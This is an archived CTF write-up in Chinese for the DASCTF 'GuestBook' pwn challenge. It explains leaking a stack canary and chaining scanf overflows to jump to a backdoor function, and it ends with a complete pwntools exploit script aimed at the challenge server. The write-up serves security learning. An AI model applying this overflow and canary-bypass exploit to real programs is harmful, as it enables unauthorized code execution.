---
title: DASCTF月赛 - GuestBook
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/12/03/GuestBook
published_at: '2023-12-03'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:b448c9764c997dc29ee0bace47e66cc15b26eae9d52a7075d89ac2d48968e21b
---

> **原文标题**：DASCTF月赛 - GuestBook
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/12/03/GuestBook>
> **发布日期**：2023-12-03 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

From CBCTF x DASCTF

## 文件分析

下载`GuestBook`, NX on, PIE off, Canary on, RELRO partial
ghidra分析为64位程序

## 解题思路

name上就是canary，首先填满name使得canary值泄露；
还要注意输入时使用的是scanf，虽然可以栈溢出，但是遇到空字符会截断，
需要多次溢出，实现跳转到`magic`后门函数

## EXPLOIT

```iseeu
from pwn import *
sh = remote('node4.buuoj.cn', 27847)

# payload 1, leak canary
sh.sendline(b'0'*23 + b'.')

sh.recvuntil(b'.\n') # skip
canary = u64(b'\0' + sh.recvuntil(b'!')[:7])
magicAddr = 0x4012c3

# payload 2, scanf 3 times to return to magic
sh.sendline(b'3')
sh.sendline(b'0'*0xa8 + p64(magicAddr)) # call magic, keep rsp balance
sh.sendline(b'0'*0x79 + p64(canary)[1:]) # fill canary except for the first 0x00
sh.sendline(b'0'*0x58) # fill canary 1st byte with 0x00

sh.interactive()
```

Done.
